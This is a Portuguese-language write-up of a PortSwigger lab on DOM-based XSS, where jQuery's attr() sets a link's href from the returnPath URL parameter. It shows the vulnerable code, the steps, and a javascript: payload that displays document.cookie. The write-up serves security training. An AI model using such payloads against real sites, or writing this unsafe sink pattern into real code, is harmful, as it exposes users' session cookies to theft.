# Lab 05 — DOM XSS in jQuery anchor href attribute sink using location.search source

**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink  
**Categoria:** XSS

## Objetivo
Fazer o link "Voltar" exibir `alert(document.cookie)` quando clicado.

## Vulnerabilidade
A página de feedback usa jQuery para definir o atributo `href` de um link "Voltar" baseado no parâmetro `returnPath` da URL. O sink é `$.attr()` do jQuery, que aceita qualquer valor incluindo o protocolo `javascript:`.

```javascript
$(function() {
  $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
});
```

## Passos para resolver
1. Acesse a página de feedback: `/feedback`
2. Observe o link "Voltar" na página
3. Na URL, adicione o parâmetro `returnPath` com um payload usando protocolo `javascript:`
4. Clique no link "Voltar" para disparar o XSS

## Payload
```
javascript:alert(document.cookie)
```

**URL completa para acessar a página:**
```
https://[LAB-ID].web-security-academy.net/feedback?returnPath=javascript:alert(document.cookie)
```

## Por que funciona
O jQuery define `href="javascript:alert(document.cookie)"` no elemento âncora. Quando o usuário clica no link, o navegador interpreta o valor do `href` como código JavaScript e o executa, exibindo os cookies da sessão. O protocolo `javascript:` em atributos `href` é suportado por todos os navegadores modernos.
